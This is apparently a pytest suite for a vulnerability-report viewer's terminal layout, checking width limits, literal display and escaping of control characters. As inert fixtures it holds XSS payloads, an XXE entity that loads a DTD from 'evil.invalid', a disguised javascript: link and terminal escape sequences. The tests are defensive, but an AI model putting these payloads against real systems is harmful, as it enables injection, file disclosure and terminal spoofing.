"""Synthetic terminal layout contracts, separate from byte-preserving export tests."""

import io
import os
import subprocess
import sys
from pathlib import Path

import pytest
import test_va_reading
from rich.cells import cell_len
from rich.console import Console

from vulnarc.display import pretty_enabled, render_report
from vulnarc.reading import ReportKind, load_case, select_report

intake = test_va_reading.intake
case = test_va_reading.case
invoke = test_va_reading.invoke
mutate = test_va_reading.mutate
set_body = test_va_reading.set_body
snapshot = test_va_reading.snapshot


def render(case, text, *, terminal_width=120, width=None, report=ReportKind.PRIMARY):
    _, record = load_case(case[0], case[1])
    ref = select_report(record, report, None)
    stdout = io.StringIO()
    stderr = io.StringIO()
    out_console = Console(file=stdout, width=terminal_width, color_system=None)
    err_console = Console(file=stderr, width=terminal_width, color_system=None)
    render_report(
        record, ref, report, text, width=width, console=out_console, metadata_console=err_console
    )
    return stdout.getvalue(), stderr.getvalue()


@pytest.mark.parametrize(
    "tty,pretty,raw,expected",
    [
        (False, False, False, False),
        (True, False, False, True),
        (False, True, False, True),
        (True, False, True, False),
        (False, False, True, False),
        (True, True, True, False),
    ],
)
def test_mode_detection(monkeypatch, tty, pretty, raw, expected):
    monkeypatch.setattr(sys.stdout, "isatty", lambda: tty)
    assert pretty_enabled(pretty=pretty, raw=raw) is expected


def test_pretty_markdown_blocks_and_metadata_stream(case):
    result = invoke(case, "read", "--pretty")
    assert result.exit_code == 0, result.output
    assert "正文 · Markdown" in result.stdout and "╭" in result.stdout and "╰" in result.stdout
    assert "# 主报告" not in result.stdout and "```sh" not in result.stdout
    assert "中文" in result.stdout and "栏" in result.stdout and "echo inert" in result.stdout
    assert "example.invalid" in result.stdout
    assert case[1] in result.stderr and "SHA-256 已核对" in result.stderr
    assert "--report translation" in result.stderr and "● 主报告" in result.stderr
    assert str(case[3]) not in result.stdout
    assert "\x1b]8;" not in result.output  # No terminal hyperlinks are emitted.


def test_terminal_default_and_raw_override(case, monkeypatch):
    monkeypatch.setattr("vulnarc.display.sys.stdout.isatty", lambda: True)
    # CliRunner replaces stdout: patch the mode at its boundary for this integration check.
    monkeypatch.setattr("vulnarc.va.pretty_enabled", lambda **kw: not kw["raw"])
    formatted = invoke(case, "read")
    assert formatted.exit_code == 0 and "正文 · Markdown" in formatted.stdout
    plain = invoke(case, "read", "--raw")
    assert plain.exit_code == 0 and plain.stdout == test_va_reading.BODY


def test_pipe_default_remains_exact_text(case):
    result = invoke(case, "read")
    assert result.exit_code == 0 and result.stdout == test_va_reading.BODY
    assert "正文 · Markdown" not in result.stdout and "╭" not in result.stdout


def test_translation_selection_remains_explicit(case):
    result = invoke(case, "read", "--pretty", "--report", "translation")
    assert result.exit_code == 0
    assert "Translation" in result.stdout and "Complete translated text" in result.stdout
    assert "● 已登记翻译" in result.stderr and "--report primary" in result.stderr
    assert "SHA-256 已核对" in result.stderr


def test_no_unregistered_translation_tab(case):
    mutate(case, lambda data: data["materials"].pop(1))
    result = invoke(case, "read", "--pretty")
    assert result.exit_code == 0 and "尚未登记翻译" in result.stderr
    assert "--report translation" not in result.stderr


@pytest.mark.parametrize(
    "options",
    [
        ["--pretty", "--raw"],
        ["--width", "39"],
        ["--width", "201"],
        ["--width", "invalid"],
    ],
)
def test_layout_parameter_errors(case, options):
    before = snapshot(case[0].parent)
    result = invoke(case, "read", *options)
    assert result.exit_code == 2
    assert "SHA-256 已核对" not in result.output
    assert before == snapshot(case[0].parent)


@pytest.mark.parametrize(
    "terminal_width,width,expected",
    [(240, None, 236), (80, None, 76), (120, 60, 60), (50, 100, 46), (40, None, 36)],
)
def test_reading_width_is_bounded_and_folds_long_code(case, terminal_width, width, expected):
    text = "# 标题\n\n```text\n" + "x" * 220 + "CODE-END\n```\n\nBODY-END"
    out, err = render(case, text, terminal_width=terminal_width, width=width)
    assert all(cell_len(line) <= terminal_width for line in (out + err).splitlines())
    tops = [line for line in (out + err).splitlines() if "╭" in line and "╮" in line]
    assert len(tops) == 2
    for line in tops:
        first, last = line.index("╭"), line.rindex("╮")
        assert cell_len(line[first : last + 1]) == expected
        assert cell_len(line[:first]) == (terminal_width - expected) // 2
    flattened = out.replace("│", "").replace(" ", "").replace("\n", "")
    assert "CODE-END" in flattened and "BODY-END" in flattened
    assert "x" * 220 in flattened  # No long code content was cropped.


def test_table_cells_wrap_instead_of_disappearing(case):
    text = "| 列 | 内容 |\n|---|---|\n| 中文 | " + "z" * 120 + "CELL-END |\n"
    out, _ = render(case, text, terminal_width=60)
    flattened = out.replace("│", "").replace("┃", "").replace(" ", "").replace("\n", "")
    assert "中文" in out and "CELL-END" in flattened and "z" * 120 in flattened


def test_metadata_is_literal_and_control_escaped(case):
    mutate(case, lambda data: data.update(title="[red]literal title[/red]\x1b[31m\u202e"))
    result = invoke(case, "read", "--pretty")
    assert result.exit_code == 0
    assert "[red]literal title[/red]" in result.stderr
    assert r"\x1b[31m" in result.stderr and r"\u202e" in result.stderr
    assert "\x1b" not in result.output and "\u202e" not in result.output


def test_pretty_failure_has_no_panel_or_verified_badge(case):
    case[3].write_text("changed since registration")
    result = invoke(case, "read", "--pretty")
    assert result.exit_code == 1 and result.stdout == ""
    assert "SHA-256 已核对" not in result.output and "正文 · Markdown" not in result.output


def test_pretty_is_readonly_and_inert(case, monkeypatch):
    before = snapshot(case[0].parent)

    def forbidden(*args, **kwargs):
        raise AssertionError("renderer started a subprocess or network operation")

    monkeypatch.setattr(subprocess, "run", forbidden)
    monkeypatch.setattr(os, "system", forbidden)
    result = invoke(case, "read", "--pretty")
    assert result.exit_code == 0
    assert before == snapshot(case[0].parent)


def test_controls_remain_visible_in_pretty_body(case):
    set_body(case, b"# text\n\x1b]52;c;inert\x07\nEND")
    result = invoke(case, "read", "--pretty")
    assert result.exit_code == 0
    assert "\x1b" not in result.output and r"\x1b]52;c;inert\x07" in result.stdout


@pytest.mark.parametrize("code", [0x061C, 0x200F, 0x202E, 0x2066])
def test_markdown_decoded_bidi_entities_remain_visible(case, code):
    set_body(case, f"# text\n&#x{code:x};\nEND".encode())
    result = invoke(case, "read", "--pretty")
    assert result.exit_code == 0
    assert chr(code) not in result.output
    assert f"\\u{code:04x}" in result.stdout


def test_pretty_uses_one_checked_read(case, monkeypatch):
    original = Path.read_bytes
    reads = []

    def changed_after_read(path):
        content = original(path)
        if path == case[3]:
            reads.append(path)
            path.write_text("changed immediately afterward")
        return content

    monkeypatch.setattr(Path, "read_bytes", changed_after_read)
    result = invoke(case, "read", "--pretty")
    assert result.exit_code == 0 and "主报告" in result.stdout and "echo inert" in result.stdout
    assert reads == [case[3]]


@pytest.mark.parametrize("terminal_width", [40, 80, 120, 160, 240])
def test_default_uses_current_screen_size(case, terminal_width):
    out, _ = render(case, "# 标题\n\n中文正文", terminal_width=terminal_width)
    top = next(line for line in out.splitlines() if "╭" in line)
    first, last = top.index("╭"), top.rindex("╮")
    assert cell_len(top[first : last + 1]) == terminal_width - 4
    assert cell_len(top[:first]) == 2


def body_rows(value):
    return [
        line.split("│", 1)[1].rsplit("│", 1)[0].strip()
        for line in value.splitlines()
        if "│" in line
    ]


def test_paragraph_and_section_breathing_space(case):
    text = "PARAGRAPH-A\n\nPARAGRAPH-B\n\n## SECTION-C\n\nSECTION-TEXT"
    out, _ = render(case, text, terminal_width=100)
    rows = body_rows(out)
    a, b, heading, following = [
        rows.index(marker) for marker in ["PARAGRAPH-A", "PARAGRAPH-B", "SECTION-C", "SECTION-TEXT"]
    ]
    assert all(not row for row in rows[a + 1 : b]) and b - a >= 3
    assert all(not row for row in rows[b + 1 : heading]) and heading - b >= 3
    assert all(not row for row in rows[heading + 1 : following]) and following - heading >= 2


def test_code_table_and_tight_list_do_not_get_internal_blank_rows(case):
    text = (
        "```text\nCODE-LINE-1\nCODE-LINE-2\n```\n\n"
        + "| 列 | 值 |\n|---|---|\n| ROW-A | a |\n| ROW-B | b |\n\n"
        + "- ITEM-A\n- ITEM-B\n"
    )
    out, _ = render(case, text, terminal_width=100)
    rows = body_rows(out)
    for first, second in [("CODE-LINE-1", "CODE-LINE-2"), ("ROW-A", "ROW-B"), ("ITEM-A", "ITEM-B")]:
        a = next(i for i, row in enumerate(rows) if first in row)
        b = next(i for i, row in enumerate(rows) if second in row)
        assert b == a + 1


def test_information_and_body_panels_are_separated(case):
    out, _ = render(case, "TEXT")
    assert out.startswith("\n")  # A blank row separates stderr info from stdout body in a TTY.


def flat(value):
    """Undo borders and wrapping so folded text can be compared with its source."""
    return "".join(char for char in value if char not in "│ \t\n")


XXE = '<!DOCTYPE r [\n  <!ENTITY % d SYSTEM "http://evil.invalid/__a__.dtd">\n  %d;\n]>\n<r>&x;</r>'
# (report body, source text that must still be readable in the terminal layout)
LOSSLESS = {
    "script": ("<script>alert(1)</script>", ["<script>alert(1)</script>"]),
    "script_in_text": ("输入 <script>alert(1)</script> 后弹窗", ["<script>alert(1)</script>"]),
    "img_onerror": ("<img src=x onerror=alert(1)>", ["<img src=x onerror=alert(1)>"]),
    "bearer": ("Authorization: Bearer <token>", ["Bearer <token>"]),
    "url_placeholder": ("请求 /users/<id>/role 接口", ["/users/<id>/role"]),
    "generic": ("返回 List<String> 类型", ["List<String>"]),
    "xxe": (XXE, XXE.splitlines()),
    "details": (
        "<details>\n<summary>展开</summary>\n\n**细节**\n\n</details>",
        ["<details>", "<summary>展开</summary>", "细节", "</details>"],
    ),
    "comment": ("BEFORE\n\n<!-- 注释 COMMENT -->\n\nAFTER", ["<!-- 注释 COMMENT -->"]),
    "inline_comment": ("BEFORE <!-- COMMENT --> AFTER", ["BEFORE <!-- COMMENT --> AFTER"]),
    "table_br": ("| a | b |\n|---|---|\n| 1 | x<br>y |", ["x<br>y"]),
    "html_is_not_markdown": (
        '<p>__proto__ a*b*c</p>\n\n见 <a href="java&#115;cript:x" title="__t__">y</a>',
        ["<p>__proto__ a*b*c</p>", '<a href="java&#115;cript:x" title="__t__">'],
    ),
    "unused_definitions": (
        "## 参考资料\n\n[1]: https://a.invalid/__init__.py\n[2]: https://b.invalid/x 'T'",
        ["[1]: https://a.invalid/__init__.py", "[2]: https://b.invalid/x 'T'"],
    ),
    "used_definition": (
        "见 [公告][1]\n\n[1]: https://a.invalid/__init__.py",
        ["公告 (https://a.invalid/__init__.py)", "[1]: https://a.invalid/__init__.py"],
    ),
    "extra_cells": ("| a | b |\n|---|---|\n| 1 | `id | base64` |", ["| 1 | `id | base64` |"]),
    "extra_cells_in_quote": ("> | a | b |\n> |---|---|\n> | 1 | 2 | CELL-3 |", ["CELL-3"]),
    "extra_cells_in_list": ("- x\n\n  | a | b |\n  |---|---|\n  | 1 | 2 | CELL-3 |", ["CELL-3"]),
    "image": ("前 ![说明](img/poc.png) 后", ["前", "说明 (img/poc.png)", "后"]),
    "image_no_alt": ("![](img/poc.png)", ["(img/poc.png)"]),
    "image_non_ascii": ("![图](<./截图/步骤 1.png> '标题')", ['图 (./截图/步骤 1.png "标题")']),
    "image_in_table": ("| a |\n|---|\n| ![说明](img/poc.png) |", ["说明 (img/poc.png)"]),
    "image_in_link": ("[![说明](a.png)](https://a.invalid)", ["(a.png)", "(https://a.invalid)"]),
    "link_title": ('[x](https://a.invalid/?q="中文" "TITLE")', ['?q="中文" "TITLE")']),
    "fence_info": ("```GET /api/users/1 HTTP/1.1\nHost: x\n```", ["GET /api/users/1 HTTP/1.1"]),
    "deep_list": ("\n".join("  " * i + f"- L{i}-END" for i in range(14)), ["L9-END", "L13-END"]),
    "deep_quote": ("> " * 25 + "DEEP-END", ["DEEP-END"]),
}


@pytest.mark.parametrize("columns", [80, 160])
@pytest.mark.parametrize("name", LOSSLESS)
def test_pretty_keeps_every_source_construct(case, monkeypatch, name, columns):
    text, expected = LOSSLESS[name]
    monkeypatch.setenv("COLUMNS", str(columns))
    set_body(case, text.encode())
    result = invoke(case, "read", "--pretty")
    assert result.exit_code == 0, result.output
    body = flat(result.stdout)
    # In document order: nothing may be hoisted out of its paragraph or table.
    positions = [body.find(flat(item)) for item in expected]
    assert -1 not in positions, (expected, result.stdout)
    assert positions == sorted(positions)
    assert all(cell_len(line) <= columns for line in result.output.splitlines())
    for options in [(), ("--raw",)]:
        assert invoke(case, "read", *options).stdout == text


@pytest.mark.parametrize("suffix", [".html", ".HTM"])
def test_html_report_is_shown_as_source(case, suffix):
    html = "<!doctype html>\n<body>\n\n    <p>__proto__</p>\n\n<pre>a\n\nb *c* END</pre>\n</body>\n"
    page = case[3].with_suffix(suffix)
    page.write_text(html, encoding="utf-8")
    fingerprint = test_va_reading.digest(page.read_bytes())
    mutate(case, lambda data: data["materials"][0].update(path=str(page), sha256=fingerprint))
    result = invoke(case, "read", "--pretty")
    assert result.exit_code == 0 and "HTML 源码" in result.stdout
    for line in html.splitlines():
        assert flat(line) in flat(result.stdout)


@pytest.mark.parametrize("terminal_width", [40, 80])
def test_table_wider_than_the_page_falls_back_to_source(case, terminal_width):
    head = "|" + "|".join(f"H{i}" for i in range(30)) + "|"
    row = "|" + "|".join(f"值{i}" for i in range(30)) + "|"
    out, _ = render(case, f"{head}\n{'|---' * 30}|\n{row}", terminal_width=terminal_width)
    assert flat(row) in flat(out)


@pytest.mark.parametrize("terminal_width", [40, 60, 80])
def test_nested_content_is_not_squeezed_out(case, terminal_width):
    for depth in range(1, 10):
        lines = ["  " * i + f"- 层{i}" for i in range(depth)]
        lines += ["", "  " * depth + "```text", "  " * depth + "中文代码结束", "  " * depth + "```"]
        out, _ = render(case, "\n".join(lines), terminal_width=terminal_width)
        assert "中文代码结束" in flat(out), depth


def test_embedded_image_data_is_announced_not_dumped(case):
    data = "data:image/png;base64," + "QUJD" * 5000
    text = f"![截图]({data})\n\n![][i]\n\n<img src=\"{data}\">\n\n[i]: <{data}>\n"
    out, _ = render(case, text)
    assert "QUJD" * 100 not in flat(out) and len(out) < 10_000
    assert out.count("data:image/png;base64,") == 4 and flat(out).count("共20000字符") == 4
    for fallback in [f"| a |\n|---|\n| 1 | ![x]({data}) |", "> " * 25 + f"![x]({data})"]:
        out, _ = render(case, fallback)
        assert "QUJD" * 100 not in flat(out) and "共20000字符" in flat(out)
    set_body(case, text.encode())
    assert invoke(case, "read", "--raw").stdout == text


def test_listed_definitions_do_not_repeat_their_marker(case):
    out, _ = render(case, "- [1]: https://a.invalid\n- [2]: https://b.invalid\n\n> [3]: c")
    assert [row for row in body_rows(out) if row] == [
        "• [1]: https://a.invalid",
        "• [2]: https://b.invalid",
        "▌ [3]: c",
        "▌",
    ]


def test_header_says_this_is_a_layout_view(case):
    result = invoke(case, "read", "--pretty")
    assert "这是排版视图" in result.stderr and "--raw" in result.stderr
    assert "排版视图" not in invoke(case, "read", "--raw").output


@pytest.mark.parametrize(
    "text",
    [
        "<b title='\x1b]0;x\x07'>\u202e</b>",
        "<!--\n\x1b[31m\u202e\n-->",
        "![a\u202e](x&#x202e;\x1b.png '&#x202e;')",
        "[x](https://a.invalid/&#x202e; '&#x202e;\x1b')",
        "[1]: https://a.invalid/\u202e\x1b[31m",
        "| a |\n|---|\n| 1 | \u202e\x1b[31m |",
        "```x\u202e \x1b[31m\ncode\n```",
    ],
)
def test_newly_visible_content_still_escapes_controls(case, text):
    set_body(case, text.encode())
    result = invoke(case, "read", "--pretty")
    assert result.exit_code == 0
    assert not set("\x1b\x07\u202e") & set(result.output)
    assert r"\u202e" in flat(result.stdout)
